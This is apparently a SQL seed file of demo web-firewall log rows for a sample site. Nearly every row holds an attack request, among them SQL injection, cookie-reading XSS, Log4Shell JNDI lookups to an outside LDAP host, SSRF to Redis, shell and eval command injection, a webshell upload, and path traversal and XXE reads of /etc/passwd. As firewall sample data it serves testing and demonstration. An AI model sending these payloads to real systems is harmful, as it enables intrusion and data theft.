INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('dd210669-7690-58a9-95f4-ea244ce85c79', 1, '117.136.88.20', '11167', '未知', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796096256408);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('eaec5c61-a4a8-57d5-ae64-90f4c8e27a6d', 1, '219.141.236.7', '63610', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796097032673);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('55cd5f66-de2d-5be0-a33a-0315d0cf10b2', 1, '219.141.236.7', '14851', '北京市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796097210146);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('842a3d06-8f10-51f0-bd36-53a739d23c79', 1, '198.51.100.23', '48941', '北京市', 'POST', 'www.miniwaf-demo.com', '/login', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'username=admin&password=123456', '', '', 10, 3, 1012, 'log', 200, 1796097516304);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('662a262b-3c63-5759-8a96-579460e1e667', 1, '220.181.38.148', '30028', '北京市', 'GET', 'www.miniwaf-demo.com', '/proxy?u=dict://127.0.0.1:6379/info', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 12, 4, 1030, 'block', 0, 1796097566487);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('c696ef43-83b6-5c46-9178-6cd02028c77a', 1, '111.206.77.5', '54232', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/info', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
X-Api-Version: ${jndi:ldap://47.98.12.7:1389/Exploit}
X-Forwarded-For: ${jndi:ldap://47.98.12.7:1389/a}', '', '', '无响应，请求被拦截', 5, 4, 1033, 'block', 0, 1796097569271);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('924c972e-4659-5243-b3e6-14aa69e11e96', 1, '180.163.220.41', '21823', '上海市', 'GET', 'www.miniwaf-demo.com', '/?name=<img src=x onerror=alert(document.cookie)>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796097576509);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('92e70d54-29d9-5904-b5ce-6fdfcc2f1576', 1, '10.0.0.88', '32431', '未知', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796097690856);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('4730ff84-2d63-5b54-a0c2-13bb5f7c1d80', 1, '180.163.220.41', '21898', '上海市', 'GET', 'www.miniwaf-demo.com', '/redirect?url=javascript:alert(1)', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796097723312);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('208547a4-fecc-59be-bc8c-1c1fdb936939', 1, '219.141.236.7', '54955', '北京市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796097841400);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('f0e079b8-8c36-5ef6-8f3c-288d099848c4', 1, '114.80.166.20', '18090', '上海市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796097867037);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('cd1bfd46-74dd-506a-b2ec-9ec875e1c546', 1, '223.104.91.7', '64014', '长沙市', 'POST', 'www.miniwaf-demo.com', '/file/upload', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'filename=cmd.jsp', '', '无响应，请求被拦截', 11, 4, 1009, 'block', 0, 1796097885729);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('afcffc15-0855-5285-8825-dcb4172568a8', 1, '36.99.44.201', '35734', '郑州市', 'GET', 'www.miniwaf-demo.com', '/diagnose?host=x;/bin/bash -i', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796097937076);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('d74cf0f9-bb2c-5976-acaa-edcdc4368fad', 1, '10.0.0.88', '31279', '未知', 'GET', 'www.miniwaf-demo.com', '/admin.php', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Nmap Scripting Engine)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796097986749);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('477f30c7-d30e-54fa-b568-a20a6ae0ddc7', 1, '111.206.77.5', '37627', '北京市', 'GET', 'www.miniwaf-demo.com', '/proxy?u=dict://127.0.0.1:6379/info', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 12, 4, 1030, 'block', 0, 1796098003603);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('e81b39e8-8f55-5725-af38-0f8d2f7a90ec', 1, '58.246.112.30', '64481', '上海市', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796098040447);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('92817082-b46e-546c-a704-c22ceb4cc3ec', 1, '58.246.112.30', '25361', '上海市', 'GET', 'www.miniwaf-demo.com', '/', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.00 (Nikto/2.5.0)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796099528977);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('a4a7f6f6-3a2f-5ea2-9dd9-f652d3fd2329', 1, '1.85.201.133', '45608', '西安市', 'GET', 'www.miniwaf-demo.com', '/admin.php', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Nmap Scripting Engine)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796099972296);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('75ea2507-4f6e-5f62-8a93-61c772007806', 1, '203.0.113.45', '50713', '上海市', 'GET', 'www.miniwaf-demo.com', '/search.php?kw=1''+and+1%3d1+union+select+table_name+from+information_schema.tables--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796101027950);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('0f711575-7a99-5e97-8ec3-ad339859a694', 1, '27.128.45.200', '27498', '石家庄市', 'GET', 'www.miniwaf-demo.com', '/news.php?id=1''+or+''1''%3d''1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796101083360);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('90bb3720-1641-596f-b687-bee08f1dce26', 1, '203.0.113.45', '37377', '上海市', 'POST', 'www.miniwaf-demo.com', '/api/run', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'code=eval(system("id"))', '', '无响应，请求被拦截', 5, 4, 1006, 'block', 0, 1796103995787);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('3965487f-a5e4-5841-bf59-123cffa1414f', 1, '27.128.45.200', '61474', '石家庄市', 'GET', 'www.miniwaf-demo.com', '/download?file=../../etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1007, 'block', 0, 1796104015793);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('629f033f-cce6-5fd0-96d5-7ef56ada7369', 1, '10.0.0.88', '19055', '未知', 'POST', 'www.miniwaf-demo.com', '/api/xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '<!DOCTYPE x [<!ENTITY y SYSTEM "file:///etc/passwd">]><x>&y;</x>', '', '无响应，请求被拦截', 6, 3, 1032, 'block', 0, 1796104749133);
